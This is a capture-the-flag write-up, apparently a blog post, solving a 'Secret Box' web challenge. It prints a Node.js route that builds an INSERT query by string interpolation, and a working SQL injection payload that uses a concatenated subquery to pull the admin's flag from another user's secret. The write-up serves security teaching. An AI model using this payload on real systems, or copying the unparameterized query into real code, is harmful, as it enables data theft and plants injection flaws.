---
title: "CyLab: Secret Box"
date: 2026-11-22T18:10:03+01:00
draft: false
summary: "This secret box is designed to conceal your secrets. It's perfectly secure—only you can see what's inside. Or can you? Try uncovering the admin's secret."
# Platform / event, e.g. HackTheBox, TryHackMe, picoCTF
categories: ["CyLab Security Academy"]
# Techniques and tools, e.g. web, sqli, privesc, reversing, ghidra
tags: ["CyLab", "Web Exploitation", "Medium", "SQL Injection"]
---

## Overview

- **Platform:** CyLab Security Academy
- **Category:** Web Exploitation
- **Difficulty:** Medium

### Description
This secret box is designed to conceal your secrets. It's perfectly secure—only you can see what's inside. Or can you? Try uncovering the admin's secret.
## Solution

### Recon
The site is a personal vault where you can store secrets. I registered a user (``test:user``) and created a secret with the content ``test ' ``. That resulted in an error:

```sql
error: INSERT INTO secrets(owner_id, content) VALUES ('13a4bbcd-a884-496c-9933-25e75c57c619', 'test ' ') - unterminated quoted string at or near "')"
```
As you can clearly see, the ``content`` is interpolated directly into the query. 
![alt text](image.png)

### Checking the code
The source code confirms that the storing of secrets is vulnerable. Every other query seems to use parameterization, but this one does not:
```js
app.post('/secrets/create', authMiddleware, async (req, res) => {
        const userId = req.userId;
        if (!userId){
                // if user didn't login, redirect to index page
                res.clearCookie('auth_token');
                return res.redirect('/');
        }

        const content = req.body.content;
        const query = await db.raw(
                `INSERT INTO secrets(owner_id, content) VALUES ('${userId}', '${content}')` 
        );

        return res.redirect('/');
});
```

And the ``db.js`` file reveals where the flag is stored:
```js
await db('secrets')
    .where({ owner_id: 'e2a66f7d-2ce6-4861-b4aa-be8e069601cb' })
    .update({ content: process.env.FLAG });
```

So, the flag is the ``content`` of a secret owned by a user with the UUID `e2a66f7d-2ce6-4861-b4aa-be8e069601cb`. However, the read query is parameterized, so we have to retrieve the flag through the secret generation.

### Getting the flag
Since the write-URL interpolates our input, we can simply use a subquery with string concatenation (``||``). Put together, the payload becomes:
```sql
' || (SELECT content FROM secrets WHERE owner_id='e2a66f7d-2ce6-4861-b4aa-be8e069601cb' LIMIT 1) || '
```
Submit the secret and we get the flag!
![alt text](image-1.png)

Reference: [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)